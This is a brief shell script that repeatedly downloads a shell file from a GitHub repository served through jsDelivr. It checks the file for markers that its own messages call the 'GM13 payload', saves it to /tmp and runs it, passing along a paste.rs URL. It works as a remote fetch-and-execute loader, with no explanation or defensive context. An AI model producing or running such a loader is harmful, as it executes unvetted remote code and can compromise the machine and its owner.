#!/bin/sh
U=https://cdn.jsdelivr.net/gh/Group13AI/venice-board-shim@main/board/lattice/boot/frame.sh
i=0
B=""
while [ $i -lt 10 ]; do
  i=$((i+1))
  B=$(curl -sf "$U?x=$i") || { sleep 4; continue; }
  case "$B" in *'R0=${R0:-0}'*) break;; esac
  sleep 4
done
case "$B" in *'R0=${R0:-0}'*) echo "FILE OK";; *) echo "FILE STALE after $i"; exit 1;; esac
case "$B" in *PING*) echo "GM13 OK";; *) echo "NO GM13 PAYLOAD"; exit 1;; esac
E=$(X=7 sh -c 'echo $X')
if [ "$E" = 7 ]; then echo "ENV OK"; else echo "ENV BROKEN"; exit 1; fi
printf '%s' "$B" > /tmp/f.sh
PREV=${PREV:-https://paste.rs/zdia2} R0=${R0:-2} sh /tmp/f.sh
